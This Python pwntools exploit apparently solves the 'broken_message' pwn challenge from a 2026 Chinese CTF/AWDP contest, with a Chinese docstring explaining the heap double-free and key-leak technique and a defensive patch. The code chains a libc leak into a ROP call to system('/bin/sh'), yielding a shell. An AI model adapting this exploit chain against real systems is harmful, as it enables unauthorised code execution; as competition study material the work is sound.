#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
broken_message —— 第三届「长城杯」防护赛半决赛（2026-03-22）AWDP-Pwn

来源：先知社区 hellor《2026 CISCN&长城杯半决赛 AWDP-PWN》
      https://xz.aliyun.com/news/91900

作者原 exp 原样保留。用法：
    本地：把 pwn / libc.so.6 放同目录，python exp.py
    远程：取消 remote 注释并改 IP/PORT（原作者环境 10.11.253.70:24723）

思路：
  1) 自研 arena，free 链表指针带 safe-linking 式保护 => 拿不到 heap
  2) 但程序注册了 SIGSEGV handler：崩溃地址被打印 + 在 heap 上的备用栈重启 main
  3) 第一轮 double free + show 得 heap^key；写 0x80808080 入 bin 触发崩溃，
     打印 0x80808080^key => 反算 key 与 heap
  4) 第二轮 known heap => 反算 key => 任意地址读写；备用栈在 heap 上 => 知栈址
  5) 读备用栈返回地址泄 libc => ret2system

补丁（防守）：把清 size 改成清 heap 指针
  原: lea rdx,[rax*4]; lea rax,dword_5140; mov dword[rdx+rax],0
  改: lea rdx,[rax*8]; lea rax,qword_50C0; mov qword[rdx+rax],0; nop
"""

from pwn import *

context(log_level="debug", os="linux", arch="amd64")

pr = lambda x: success('\x1b[01;38;5;214m' + hex(x) + '\x1b[0m')
sl = lambda x: p.sendline(x)
s = lambda x: p.send(x)
rt = lambda x: p.recvuntil(x)
ru = lambda x: u64(p.recv(x).ljust(8, b'\x00'))
ri = lambda x: int(p.recv(x), 16)
it = lambda: p.interactive()

FILE = './pwn'
HOST = 'TARGET'
PORT = 24723

p = process(FILE)
# p = remote(HOST, PORT)

elf_file = ELF(FILE)
libc_file = ELF('./libc.so.6')

context.log_level = 'debug'
context(arch=elf_file.arch, bits=elf_file.bits,
        endian=elf_file.endian, os=elf_file.os)


def add(idx, size, content):
    rt(">>")
    sl('1')
    rt(": ")
    sl(str(idx))
    rt(": ")
    sl(str(size))
    rt(": ")
    s(content)


def free(idx):
    rt(">>")
    sl('2')
    rt(": ")
    sl(str(idx))


def show(idx):
    rt(">>")
    sl('3')
    rt(": ")
    sl(str(idx))


def edit(idx, content):
    rt(">>")
    sl('4')
    rt(": ")
    sl(str(idx))
    rt(": ")
    s(content)


def pwn():
    # ---- 第一轮 ----
    add(0, 0x100, b'\x80' * 4)
    free(0)
    free(0)
    show(0)
    key_a = ru(4)
    pr(key_a)

    add(1, 0x100, b'\x80\x80\x80\x80')
    add(2, 0x100, b'\x80\x80\x80\x80')
    add(3, 0x100, b'')

    rt('0x')
    key_1 = ri(12) ^ 0x80808080
    heap_address_1 = (key_1 ^ key_a) - 4
    pr(heap_address_1)

    # ---- 第二轮 ----
    add(0, 0x100, b'\x80' * 4)
    free(0)
    free(0)
    show(0)
    key_b = ru(4)

    heap_address_2 = heap_address_1 + 0x4000 + 4
    srop_address = heap_address_1 - 0xc28 + 0x640
    key_2 = heap_address_2 ^ key_b
    pr(srop_address)

    add(1, 0x100, p64(srop_address ^ key_2)[0:4])
    add(2, 0x100, b'0')
    add(3, 0x100, b'0')
    show(3)

    libc_base_address = u64(p.recv(6) + b'\x00\x00') - 0x45330
    pr(libc_base_address)

    ret_gadget = libc_file.search(asm("ret"), executable=True).__next__() + libc_base_address
    pop_rdi_gadget = libc_file.search(asm("pop rdi; ret"), executable=True).__next__() + libc_base_address
    bin_sh_address = libc_file.search('/bin/sh').__next__() + libc_base_address
    system_address = libc_file.sym['system'] + libc_base_address

    edit(3, p64(pop_rdi_gadget) + p64(bin_sh_address) + p64(ret_gadget) + p64(system_address))

    rt('>>')
    sl('5')
    it()


if __name__ == '__main__':
    pwn()
